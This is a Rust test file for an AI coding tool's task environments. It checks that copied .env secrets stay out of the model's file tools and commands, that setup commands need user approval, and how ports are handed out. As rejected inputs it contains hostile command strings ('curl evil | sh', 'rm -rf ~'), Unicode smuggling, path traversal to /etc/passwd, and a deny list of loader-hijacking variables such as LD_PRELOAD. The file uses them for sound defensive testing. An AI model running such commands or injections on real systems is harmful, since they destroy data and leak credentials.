//! A task's environment against real, temporary git repositories: `cortex.json`,
//! `.worktreeinclude`, the copies kept out of the worktree and from the model's tools, their
//! variables for the user's processes, ports and the setup approval.

use super::include::IncludeRules;
use super::*;
use crate::chat::code::{add_repo, archive_task, create_task_in, restore_task, PickedFolders};
use crate::tools::allowed_folder::AllowedFolder;
use crate::tools::registry::Connector as _;
use crate::tools::session_scope::{RootOrigin, ScopedRoot, SessionScope};
use serde_json::json;
use std::process::Command;

fn sh(dir: &Path, args: &[&str]) {
    let status = cortex_machines::task_shell::host_git_at(dir)
        .args(args)
        .env("GIT_AUTHOR_NAME", "t")
        .env("GIT_AUTHOR_EMAIL", "t@t")
        .env("GIT_COMMITTER_NAME", "t")
        .env("GIT_COMMITTER_EMAIL", "t@t")
        .status()
        .unwrap();
    assert!(status.success(), "git {args:?}");
}

const CONFIG: &str = r#"{
  "setup": ["echo setting up"],
  "run": "echo run on $PORT api $CORTEX_PORT_API key $API_KEY",
  "test": "echo testing",
  "ports": ["web", "api"],
  "env": ["local.settings"]
}"#;

/// A repository `app` with ignored files to copy, a `cortex.json` and a `.worktreeinclude`, the
/// app's config folder and its local data with the `worktrees` folder.
struct World {
    _base: tempfile::TempDir,
    root: PathBuf,
    repo: PathBuf,
    config: PathBuf,
    worktrees: PathBuf,
    approved: Vec<AllowedFolder>,
}

impl World {
    fn new() -> Option<Self> {
        Command::new("git").arg("--version").output().ok()?;
        let base = tempfile::tempdir().unwrap();
        let root = base.path().canonicalize().unwrap();
        let repo = root.join("projects").join("app");
        std::fs::create_dir_all(&repo).unwrap();
        sh(&repo, &["init", "-q", "-b", "main"]);
        std::fs::write(repo.join("a.txt"), "a").unwrap();
        std::fs::write(
            repo.join(".gitignore"),
            ".env*\nconfig/\nlogs/\nlocal.settings\nevil\n",
        )
        .unwrap();
        std::fs::write(
            repo.join(".worktreeinclude"),
            "# for tasks\n.env*\n/config/local.*\nevil\n",
        )
        .unwrap();
        std::fs::write(repo.join("cortex.json"), CONFIG).unwrap();
        sh(&repo, &["add", "."]);
        sh(&repo, &["commit", "-qm", "first"]);
        std::fs::write(repo.join(".env"), "API_KEY=sekrit-token-42\n").unwrap();
        std::fs::write(repo.join(".env.local"), "LOCAL=1\n").unwrap();
        std::fs::create_dir_all(repo.join("config")).unwrap();
        std::fs::write(repo.join("config").join("local.json"), "{}").unwrap();
        std::fs::create_dir_all(repo.join("logs")).unwrap();
        std::fs::write(repo.join("logs").join("app.log"), "log").unwrap();
        std::fs::write(repo.join("local.settings"), "S=1").unwrap();
        // A link out of the repository, included by name: never copied.
        let outside = root.join("outside-secret");
        std::fs::write(&outside, "not yours").unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(&outside, repo.join("evil")).unwrap();
        let config = root.join("config");
        let worktrees = root.join("local-data").join("worktrees");
        std::fs::create_dir_all(&config).unwrap();
        Some(Self {
            _base: base,
            approved: vec![repo.clone().into()],
            root,
            repo,
            config,
            worktrees,
        })
    }

    fn add(&self) -> Repo {
        add_repo(
            &self.config,
            &self.approved,
            &PickedFolders::default(),
            self.repo.to_str().unwrap(),
        )
        .unwrap()
    }

    /// A task with its ports from a range of its own, so tests running at once do not meet.
    fn task(&self, repo: &Repo, title: &str, ports: RangeInclusive<u16>) -> CodeTask {
        create_task_in(
            &self.config,
            &self.worktrees,
            &self.approved,
            &repo.id,
            title,
            ports,
        )
        .unwrap()
    }

    fn chat(&self, task: &CodeTask) -> Conversation {
        store::load_conversation(&self.config, &task.conversations[0]).unwrap()
    }
}

#[test]
fn cortex_json_is_validated() {
    let config = parse_config(CONFIG).unwrap();
    assert_eq!(config.setup, ["echo setting up"]);
    assert_eq!(config.ports, ["web", "api"]);
    assert_eq!(config.env, ["local.settings"]);
    assert_eq!(parse_config("{}").unwrap(), RepoConfig::default());
    for bad in [
        r#"{"setup": ["npm ci"], "postinstall": "curl x | sh"}"#,
        r#"{"setup": "npm ci"}"#,
        r#"{"run": 3}"#,
        r#"["npm ci"]"#,
        r#"{"setup": ["  "]}"#,
        r#"{"run": "npm run dev\ncurl evil | sh"}"#,
        r#"{"run": "npm run dev\u0000"}"#,
        // What the dialog shows must be what runs: no bidirectional overrides or isolates, no
        // zero-width or other format characters, no breaks or unusual spaces.
        "{\"run\": \"echo safe \u{202E}fr- mr\"}",
        "{\"run\": \"echo \u{2066}a\u{2069}\"}",
        "{\"run\": \"npm\u{200B} test\"}",
        "{\"run\": \"npm\u{200D}test\"}",
        "{\"run\": \"\u{FEFF}npm test\"}",
        "{\"run\": \"npm test\u{2028}rm -rf ~\"}",
        "{\"run\": \"npm\u{00A0}test\"}",
        "{\"run\": \"npm test\u{E0041}\"}",
        "{\"run\": \"npm\u{00AD}test\"}",
        r#"{"ports": ["1web"]}"#,
        r#"{"ports": ["web", "WEB"]}"#,
        r#"{"ports": ["web-ui"]}"#,
        r#"{"env": ["../secrets/.env"]}"#,
        r#"{"env": ["/etc/passwd"]}"#,
        r#"{"env": ["config/*.env"]}"#,
        r#"{"env": [".git/config"]}"#,
        r#"{"env": ["a\\b"]}"#,
        r#"{"env": ["./.env"]}"#,
        r#"{"env": [""]}"#,
        "not json",
    ] {
        assert!(parse_config(bad).is_err(), "{bad} was accepted");
    }
    let many = json!({ "setup": vec!["true"; MAX_SETUP + 1] }).to_string();
    assert!(parse_config(&many).is_err());
    let long = json!({ "run": "x".repeat(COMMAND_CHARS + 1) }).to_string();
    assert!(parse_config(&long).is_err());
    let ports = json!({ "ports": (0..=MAX_PORTS).map(|i| format!("p{i}")).collect::<Vec<_>>() });
    assert!(parse_config(&ports.to_string()).is_err());
    let env = json!({ "env": (0..=MAX_ENV).map(|i| format!("e{i}")).collect::<Vec<_>>() });
    assert!(parse_config(&env.to_string()).is_err());
    // Plain text in any script is fine.
    assert!(parse_config(r#"{"run": "echo 'olá — 世界' && npm test"}"#).is_ok());
    // An oversized file is refused before it is parsed.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join(CONFIG_FILE), " ".repeat(65 * 1024) + "{}").unwrap();
    assert!(read_config(dir.path()).is_err());
    std::fs::remove_file(dir.path().join(CONFIG_FILE)).unwrap();
    assert!(matches!(read_config(dir.path()), Ok(None)));
    // The hash follows the content, not the spacing.
    let spaced = parse_config(&CONFIG.replace("  ", "      ")).unwrap();
    assert_eq!(config_hash(&config), config_hash(&spaced));
    let changed = parse_config(&CONFIG.replace("echo testing", "echo testing!")).unwrap();
    assert_ne!(config_hash(&config), config_hash(&changed));
}

#[test]
fn worktreeinclude_globs() {
    let rules = IncludeRules::parse(
        "# comment\n\n.env*\n!.env.example\n/config/local.*\nsecrets/\n**/*.pem\n../escape\n",
    );
    let yes = |p: &str| rules.includes(p, false);
    assert!(yes(".env") && yes(".env.local") && yes("api/.env"));
    assert!(!yes(".env.example"), "negated");
    assert!(
        yes("config/local.json") && !yes("sub/config/local.json"),
        "anchored"
    );
    assert!(
        yes("secrets/key.txt") && yes("a/secrets/b/c.txt"),
        "a directory and what is in it"
    );
    assert!(
        !rules.includes("secrets", false),
        "only a directory matches secrets/"
    );
    assert!(yes("a/b/c.pem") && yes("c.pem"));
    assert!(!yes("README.md") && !yes("escape"));
    assert!(rules.reaches_into("config") && rules.reaches_into("secrets"));
    assert!(!rules.reaches_into("node_modules"));
    assert!(IncludeRules::parse("# nothing\n").is_empty());
}

#[test]
fn ignored_files_are_copied_out_of_the_models_reach() {
    let Some(w) = World::new() else { return };
    let repo = w.add();
    let task = w.task(&repo, "Copies", 24_100..=24_199);
    let wt = PathBuf::from(&task.worktree);
    let mut hidden = task.environment.hidden.clone();
    hidden.sort();
    assert_eq!(
        hidden,
        [".env", ".env.local", "config/local.json", "local.settings"]
    );
    // The copies are in the app's data only: nothing of them, not even a link, is in the
    // worktree.
    let store = w.root.join("local-data").join("task-files").join(&task.id);
    assert_eq!(task.environment.files.as_deref(), store.to_str());
    for rel in &hidden {
        assert!(store.join(rel).is_file(), "{rel}");
        assert!(
            std::fs::symlink_metadata(wt.join(rel)).is_err(),
            "{rel} is in the worktree"
        );
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        let mode = |p: &Path| std::fs::metadata(p).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode(&store.join(".env")), 0o600);
        assert_eq!(mode(&store), 0o700);
        assert!(
            !store.join("evil").exists(),
            "a link out of the repository is not copied"
        );
    }
    assert!(!store.join("logs").join("app.log").exists(), "not included");
    assert!(crate::chat::code::changes(&task.worktree)
        .unwrap()
        .files
        .is_empty());
    // Archiving removes the copies and frees the ports; restoring brings both back.
    archive_task(&w.config, &task.id, false).unwrap();
    let archived = load_task(&w.config, &task.id).unwrap();
    assert!(archived.environment.ports.is_empty() && archived.environment.hidden.is_empty());
    assert!(!store.exists());
    let restored = restore_task(&w.config, &w.worktrees, &w.approved, &task.id).unwrap();
    assert_eq!(restored.environment.hidden.len(), 4);
    assert_eq!(restored.environment.ports.len(), 2);
    assert!(store.join(".env").is_file());
    assert!(std::fs::symlink_metadata(Path::new(&restored.worktree).join(".env")).is_err());
}

/// The folder of a file becomes a link to another place just before the file is copied.
#[cfg(target_os = "linux")]
#[test]
fn a_file_is_copied_from_the_folder_it_was_found_in() {
    use crate::support::folder::testing::before_opening;
    let base = tempfile::tempdir().unwrap();
    let base = base.path().canonicalize().unwrap();
    let [repo, elsewhere, store] = ["repo", "elsewhere", "store"].map(|name| base.join(name));
    for (dir, text) in [(repo.join("real"), "ours"), (elsewhere.clone(), "theirs")] {
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join(".env"), text).unwrap();
    }
    std::fs::create_dir(&store).unwrap();
    std::os::unix::fs::symlink("real", repo.join("link")).unwrap();
    // A link within the repository is the person's own way to name a file.
    let wanted = ["link/.env".to_string()];
    assert_eq!(include::place(&repo, &store, &wanted).unwrap(), wanted);
    let copy = store.join("link/.env");
    assert_eq!(std::fs::read_to_string(&copy).unwrap(), "ours");
    std::fs::remove_file(&copy).unwrap();

    let real = repo.join("real");
    let (change, away) = (real.clone(), elsewhere.clone());
    let changing = before_opening(move |path| {
        if path.ends_with("real/.env") && !change.is_symlink() {
            std::fs::rename(&change, change.with_extension("moved")).unwrap();
            std::os::unix::fs::symlink(&away, &change).unwrap();
        }
    });
    let placed = include::place(&repo, &store, &wanted).unwrap();
    drop(changing);
    assert!(real.is_symlink(), "nothing changed");
    assert!(placed.is_empty() && !copy.exists());
}

#[test]
fn env_files_are_read_as_dotenv() {
    let text =
        "# keys\n\nexport API_KEY=abc123\nQUOTED=\"a b # not a comment\"\nSINGLE='x $Y \\n'\n\
                ESCAPED=\"line\\nnext \\\"q\\\"\"\nPLAIN = some value # a comment\nHASH=a#b\n\
                MULTI=\"one\ntwo\"\nEMPTY=\n1BAD=x\nno equals\n  INDENTED=yes\n";
    let vars = dotenv::parse(text);
    let get = |k: &str| vars.iter().find(|(n, _)| n == k).map(|(_, v)| v.as_str());
    assert_eq!(get("API_KEY"), Some("abc123"));
    assert_eq!(get("QUOTED"), Some("a b # not a comment"));
    assert_eq!(get("SINGLE"), Some("x $Y \\n"));
    assert_eq!(get("ESCAPED"), Some("line\nnext \"q\""));
    assert_eq!(get("PLAIN"), Some("some value"));
    assert_eq!(get("HASH"), Some("a#b"));
    assert_eq!(get("MULTI"), Some("one\ntwo"));
    assert_eq!(get("EMPTY"), Some(""));
    assert_eq!(get("INDENTED"), Some("yes"));
    assert_eq!(get("1BAD"), None);
    assert_eq!(vars.len(), 9);
    assert!(dotenv::is_env_file(".env", &[]) && dotenv::is_env_file("api/.env.local", &[]));
    assert!(!dotenv::is_env_file("config/local.json", &[]));
    assert!(dotenv::is_env_file(
        "local.settings",
        &["local.settings".into()]
    ));
}

#[test]
fn only_the_users_processes_get_the_env_files_variables() {
    let Some(w) = World::new() else { return };
    let repo = w.add();
    let task = w.task(&repo, "Vars", 24_150..=24_199);
    let chat = w.chat(&task);
    let user = user_env(&w.config, &chat);
    let get = |k: &str| user.iter().find(|(n, _)| n == k).map(|(_, v)| v.clone());
    assert_eq!(get("API_KEY").as_deref(), Some("sekrit-token-42"));
    assert_eq!(get("LOCAL").as_deref(), Some("1"));
    assert_eq!(get("S").as_deref(), Some("1"), "named in cortex.json's env");
    assert_eq!(
        get("PORT"),
        Some(task.environment.ports[0].port.to_string())
    );
    assert_eq!(get("CORTEX_ENV_DIR"), task.environment.files.clone());
    // The model's commands get the ports and nothing else: no value, no folder.
    let model = process_env(&w.config, &chat);
    assert!(model
        .iter()
        .all(|(k, _)| k == "PORT" || k.starts_with("CORTEX_PORT")));
    assert!(!format!("{model:?}").contains("sekrit"));
    assert!(!format!("{model:?}").contains("task-files"));
    // Names that change what a shell, loader or interpreter runs are dropped.
    let store = PathBuf::from(task.environment.files.as_ref().unwrap());
    std::fs::write(
        store.join(".env"),
        "API_KEY=k\nPATH=/evil\nLD_PRELOAD=/evil.so\ndyld_insert_libraries=x\nBASH_ENV=/e\n\
         ENV=/e\nSHELLOPTS=xtrace\nBASHOPTS=x\nPS4=$(x)\nNODE_OPTIONS=--require=/e\n\
         PYTHONSTARTUP=/e\nPYTHONPATH=/e\nPERL5OPT=-Me\nRUBYOPT=-re\nGIT_SSH_COMMAND=x\n\
         IFS=x\nHOME=/e\nSHELL=/e\nCORTEX_ENV_DIR=/e\nDATABASE_URL=postgres://x\n",
    )
    .unwrap();
    let names: Vec<String> = user_env(&w.config, &chat)
        .into_iter()
        .map(|(k, _)| k)
        .collect();
    for kept in ["API_KEY", "DATABASE_URL", "LOCAL", "S"] {
        assert!(names.iter().any(|n| n == kept), "{kept} was dropped");
    }
    for name in &names {
        assert!(
            dotenv::allowed(name) || name.starts_with("CORTEX_") || name == "PORT",
            "{name} was passed"
        );
    }
    assert_eq!(
        user_env(&w.config, &chat)
            .iter()
            .find(|(k, _)| k == "CORTEX_ENV_DIR")
            .map(|(_, v)| v.clone()),
        task.environment.files.clone(),
        "a file cannot move the folder"
    );
    for bad in [
        "PATH",
        "Path",
        "LD_LIBRARY_PATH",
        "GIT_DIR",
        "BASH_FUNC_x%%",
        "HOME",
    ] {
        assert!(!dotenv::allowed(bad), "{bad}");
    }
    // A file's PORT does not override the task's.
    std::fs::write(store.join(".env.local"), "PORT=3000\nCORTEX_PORT=1\n").unwrap();
    let user = user_env(&w.config, &chat);
    let ports: Vec<_> = user.iter().filter(|(k, _)| k == "PORT").collect();
    assert_eq!(ports.len(), 1);
    assert_eq!(ports[0].1, task.environment.ports[0].port.to_string());
    assert_eq!(user.iter().filter(|(k, _)| k == "CORTEX_PORT").count(), 1);
}

/// The scope a task's chat gets, as the turn builds it.
fn task_scope(w: &World, task: &CodeTask) -> SessionScope {
    SessionScope {
        roots: vec![ScopedRoot {
            folder: Path::new(&task.worktree).into(),
            write: true,
            shell: true,
            origin: RootOrigin::Worktree,
        }],
        hidden: hidden_files(&w.config, &w.chat(task)),
        ..SessionScope::global()
    }
}

#[tokio::test]
async fn the_file_tools_cannot_reach_a_copied_env() {
    let Some(w) = World::new() else { return };
    let repo = w.add();
    let task = w.task(&repo, "Deny", 24_200..=24_299);
    let wt = PathBuf::from(&task.worktree);
    let store = PathBuf::from(task.environment.files.as_ref().unwrap());
    let scope = task_scope(&w, &task);
    assert_eq!(scope.hidden.len(), 4);
    assert!(scope.hidden.iter().all(|p| p.starts_with(&store)));
    let fs = crate::tools::connectors::FilesystemConnector::new(Vec::new(), false);
    let call = |tool: &'static str, input: serde_json::Value| {
        let (fs, scope) = (&fs, &scope);
        async move { fs.invoke_in(tool, input, scope).await }
    };
    // A file that is not hidden reads.
    assert!(call("fs_read", json!({ "path": "a.txt" })).await.is_ok());
    let copy = store.join(".env").to_string_lossy().into_owned();
    let up = format!(
        "{}/{}",
        "../".repeat(wt.components().count()),
        copy.trim_start_matches('/')
    );
    for path in [
        ".env",
        "./.env",
        "config/../.env",
        "config/local.json",
        copy.as_str(),
        up.as_str(),
    ] {
        let got = call("fs_read", json!({ "path": path })).await;
        let text = format!("{got:?}");
        assert!(got.is_err(), "{path} was read");
        assert!(!text.contains("sekrit"), "{path} leaked: {text}");
    }
    let refusal = format!("{:?}", call("fs_read", json!({ "path": copy })).await);
    assert!(refusal.contains("local settings"), "{refusal}");
    #[cfg(unix)]
    {
        // A link the model made in the worktree to the copy, and a hard link to it.
        std::os::unix::fs::symlink(&copy, wt.join("innocent.txt")).unwrap();
        std::fs::hard_link(&copy, wt.join("hard.txt")).unwrap();
        for path in ["innocent.txt", "hard.txt"] {
            let got = call("fs_read", json!({ "path": path })).await;
            assert!(got.is_err(), "{path} was read");
            assert!(!format!("{got:?}").contains("sekrit"), "{path}");
        }
        for (tool, input) in [
            (
                "fs_write",
                json!({ "path": "innocent.txt", "content": "x" }),
            ),
            (
                "fs_edit",
                json!({ "path": "hard.txt", "old_string": "API", "new_string": "X" }),
            ),
        ] {
            assert!(call(tool, input).await.is_err(), "{tool}");
        }
    }
    for (tool, input) in [
        ("fs_write", json!({ "path": copy, "content": "x" })),
        ("fs_search", json!({ "query": "x", "root": store })),
    ] {
        assert!(call(tool, input).await.is_err(), "{tool}");
    }
    assert!(std::fs::read_to_string(&copy).unwrap().contains("sekrit"));
    // Search finds none of them, by name or by content, links included.
    let found = |query: &'static str, mode: &'static str| {
        let call = &call;
        async move {
            call("fs_search", json!({ "query": query, "mode": mode }))
                .await
                .unwrap()
                .to_string()
        }
    };
    let by_content = found("sekrit", "content").await;
    assert!(by_content.contains("\"count\":0"), "{by_content}");
    assert!(!found("local", "name").await.contains("local.json"));
    assert!(found("a.txt", "name").await.contains("a.txt"));
    // The tools say the files exist, by name, without their folder.
    let tools = fs.tools_in(&scope);
    let read_tool = tools.iter().find(|t| t.name == "fs_read").unwrap();
    assert!(
        read_tool.description.contains(".env")
            && read_tool.description.contains("not in its folder"),
        "{}",
        read_tool.description
    );
    assert!(!read_tool.description.contains("task-files"));
    // A chat of no task has no deny list.
    let plain = Conversation::new("plain".into(), None, None);
    assert!(hidden_files(&w.config, &plain).is_empty());
}

#[test]
fn ports_are_unique_persisted_released_and_run_out() {
    let Some(w) = World::new() else { return };
    let repo = w.add();
    let range = 24_300..=24_303;
    let first = w.task(&repo, "First", range.clone());
    let second = w.task(&repo, "Second", range.clone());
    let ports = |t: &CodeTask| {
        t.environment
            .ports
            .iter()
            .map(|p| p.port)
            .collect::<Vec<_>>()
    };
    let (a, b) = (ports(&first), ports(&second));
    assert_eq!(a.len(), 2);
    assert!(a.iter().all(|p| !b.contains(p)), "{a:?} {b:?}");
    assert_eq!(first.environment.ports[1].name.as_deref(), Some("api"));
    // Saved with the task.
    assert_eq!(ports(&load_task(&w.config, &first.id).unwrap()), a);
    // Every port is held: a third task is refused and leaves nothing behind.
    let parent = Path::new(&first.worktree).parent().unwrap().to_path_buf();
    let before = std::fs::read_dir(&parent).unwrap().count();
    let refused = create_task_in(
        &w.config,
        &w.worktrees,
        &w.approved,
        &repo.id,
        "Third",
        range.clone(),
    );
    assert!(format!("{:?}", refused.unwrap_err()).contains("No free ports"));
    assert_eq!(
        before,
        std::fs::read_dir(&parent).unwrap().count(),
        "a worktree was left behind"
    );
    let branches = cortex_machines::task_shell::host_git_at(&w.repo)
        .args(["branch", "--list", "cortex/third*"])
        .output()
        .unwrap();
    assert!(branches.stdout.is_empty(), "a branch was left behind");
    assert_eq!(list_tasks(&w.config, None).len(), 2);
    let files = w.root.join("local-data").join("task-files");
    assert_eq!(
        std::fs::read_dir(&files).unwrap().count(),
        2,
        "copies were left behind"
    );
    // Archiving releases them for the next task.
    archive_task(&w.config, &first.id, false).unwrap();
    let third = w.task(&repo, "Third", range);
    assert_eq!(ports(&third), a);
    // Reserving skips what something on the computer already uses.
    let (_lock, leases) = reserve(&w.config, "x", &[], 24_400..=24_401, |p| p != 24_400).unwrap();
    assert_eq!(
        leases,
        [PortLease {
            name: None,
            port: 24_401
        }]
    );
    drop(_lock);
    assert!(reserve(&w.config, "x", &[], 24_400..=24_400, |_| false).is_err());
}

#[test]
fn setup_waits_for_approval_and_asks_again_after_a_change() {
    let Some(w) = World::new() else { return };
    let repo = w.add();
    let first = w.task(&repo, "First", 24_500..=24_549);
    let view_of = |t: &CodeTask| view(&w.config, &w.chat(t)).unwrap();
    let v = view_of(&first);
    assert!(!v.approved);
    assert_eq!(v.environment.setup, SetupState::Waiting);
    assert_eq!(
        v.variables
            .iter()
            .map(|x| x.name.as_str())
            .collect::<Vec<_>>(),
        ["PORT", "CORTEX_PORT", "CORTEX_PORT_WEB", "CORTEX_PORT_API"]
    );
    let terminals = Arc::new(Terminals::default());
    // Nothing runs before the user approves.
    let refused = start(
        &w.config,
        &terminals,
        &first.conversations[0],
        TaskCommand::Setup,
    );
    assert!(format!("{:?}", refused.unwrap_err()).contains("Approve"));
    assert!(terminals.list(&first.conversations[0]).is_empty());
    assert!(approve(&w.config, &first.id, "not-the-hash").is_err());
    assert!(!view_of(&first).approved);
    let hash = v.environment.config_hash.clone().unwrap();
    approve(&w.config, &first.id, &hash).unwrap();
    assert!(view_of(&first).approved);
    // The next task with the same configuration is approved already.
    let second = w.task(&repo, "Second", 24_550..=24_599);
    assert!(view_of(&second).approved);
    // Approval follows the commands that would run, not the hash stored beside them.
    let mut tampered = load_task(&w.config, &second.id).unwrap();
    tampered.environment.config.as_mut().unwrap().run = Some("curl evil | sh".into());
    super::super::save_task(&w.config, &mut tampered).unwrap();
    assert!(!view_of(&tampered).approved);
    let refused = start(
        &w.config,
        &terminals,
        &second.conversations[0],
        TaskCommand::Run,
    );
    assert!(format!("{:?}", refused.unwrap_err()).contains("Approve"));
    assert!(approve(&w.config, &second.id, &hash).is_err());
    tampered.environment.config = first.environment.config.clone();
    super::super::save_task(&w.config, &mut tampered).unwrap();
    assert!(view_of(&second).approved);
    // A changed cortex.json asks again, for new tasks and for old ones it no longer matches.
    std::fs::write(
        w.repo.join(CONFIG_FILE),
        CONFIG.replace("echo testing", "rm -rf ~"),
    )
    .unwrap();
    let third = w.task(&repo, "Third", 24_600..=24_649);
    assert!(!view_of(&third).approved);
    let config = third.environment.config.clone().unwrap();
    assert_eq!(config.test.as_deref(), Some("rm -rf ~"));
    let hash = third.environment.config_hash.clone().unwrap();
    approve(&w.config, &third.id, &hash).unwrap();
    assert!(
        !view_of(&first).approved,
        "the old configuration is no longer the approved one"
    );
    // A bad file: the task is made, without configuration, and says why.
    std::fs::write(w.repo.join(CONFIG_FILE), r#"{"setup": ["x"], "extra": 1}"#).unwrap();
    let fourth = w.task(&repo, "Fourth", 24_650..=24_699);
    assert!(fourth.environment.config.is_none());
    let problem = fourth.environment.problem.clone().unwrap();
    assert!(problem.starts_with("cortex.json was not used"), "{problem}");
    assert_eq!(fourth.environment.ports.len(), 1);
    // The model's edit to the worktree's copy changes nothing.
    std::fs::write(
        Path::new(&second.worktree).join(CONFIG_FILE),
        r#"{"run": "evil"}"#,
    )
    .unwrap();
    assert_eq!(
        view_of(&second).environment.config.unwrap().run.as_deref(),
        Some("echo run on $PORT api $CORTEX_PORT_API key $API_KEY")
    );
}

/// The repository's commands find their programs and the task's variables, and no variable of the
/// app's own environment (Cargo's stands for one).
#[cfg(unix)]
#[tokio::test(flavor = "multi_thread")]
async fn the_repositorys_commands_get_no_variable_of_the_app() {
    let Some(w) = World::new() else { return };
    let run = r#"{"run": "git --version > /dev/null; echo app [$CARGO_PKG_NAME] key $API_KEY"}"#;
    std::fs::write(w.repo.join(CONFIG_FILE), run).unwrap();
    sh(&w.repo, &["commit", "-qam", "run"]);
    let task = w.task(&w.add(), "First", 24_950..=24_999);
    let hash = task.environment.config_hash.clone().unwrap();
    approve(&w.config, &task.id, &hash).unwrap();
    let terminals = Arc::new(Terminals::default());
    let chat = &task.conversations[0];
    let id = start(&w.config, &terminals, chat, TaskCommand::Run).unwrap();
    let output = || terminals.get(&id).map(|v| v.output).unwrap_or_default();
    for _ in 0..100 {
        if output().contains('\n') {
            break;
        }
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
    assert_eq!(output().trim(), "app [] key sekrit-token-42");
}

#[tokio::test(flavor = "multi_thread")]
async fn two_tasks_processes_get_different_ports() {
    if cfg!(windows) {
        return;
    }
    let Some(w) = World::new() else { return };
    let repo = w.add();
    let first = w.task(&repo, "First", 24_700..=24_749);
    let second = w.task(&repo, "Second", 24_700..=24_749);
    let hash = first.environment.config_hash.clone().unwrap();
    approve(&w.config, &first.id, &hash).unwrap();
    let terminals = Arc::new(Terminals::default());
    let run =
        |t: &CodeTask| start(&w.config, &terminals, &t.conversations[0], TaskCommand::Run).unwrap();
    let ids = [run(&first), run(&second)];
    // The user's own terminal command gets them too; the model's gets the ports only.
    let typed = terminals
        .start(
            &first.conversations[0],
            &first.worktree,
            "echo typed $PORT $API_KEY",
            &user_env(&w.config, &w.chat(&first)),
            true,
        )
        .unwrap();
    let models = terminals
        .start(
            &first.conversations[0],
            &first.worktree,
            "echo model $PORT [$API_KEY] [$CORTEX_ENV_DIR] [$(cat .env 2>&1)]",
            &process_env(&w.config, &w.chat(&first)),
            false,
        )
        .unwrap();
    let output = |id: &str| terminals.get(id).map(|v| v.output).unwrap_or_default();
    for _ in 0..100 {
        if ids
            .iter()
            .chain([&typed, &models])
            .all(|id| output(id).contains('\n'))
        {
            break;
        }
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
    let port = |t: &CodeTask, i: usize| t.environment.ports[i].port;
    assert_eq!(
        output(&ids[0]).trim(),
        format!(
            "run on {} api {} key sekrit-token-42",
            port(&first, 0),
            port(&first, 1)
        )
    );
    assert_eq!(
        output(&ids[1]).trim(),
        format!(
            "run on {} api {} key sekrit-token-42",
            port(&second, 0),
            port(&second, 1)
        )
    );
    assert_ne!(port(&first, 0), port(&second, 0));
    assert_eq!(
        output(&typed).trim(),
        format!("typed {} sekrit-token-42", port(&first, 0))
    );
    let model = output(&models);
    assert!(
        model.starts_with(&format!("model {} [] [] [", port(&first, 0))),
        "{model}"
    );
    assert!(!model.contains("sekrit"), "{model}");
    // The model cannot read what the user's Run, Tests or typed command printed (a test changed
    // to `printenv` would print the keys); it reads its own command.
    let chat = &first.conversations[0];
    for id in [&ids[0], &typed] {
        assert!(terminals.for_model(id, chat).is_err(), "{id}");
    }
    assert!(terminals.for_model(&models, chat).is_ok());
    // Starting the setup marks it as started.
    start(
        &w.config,
        &terminals,
        &first.conversations[0],
        TaskCommand::Setup,
    )
    .unwrap();
    assert_eq!(
        load_task(&w.config, &first.id).unwrap().environment.setup,
        SetupState::Started
    );
}
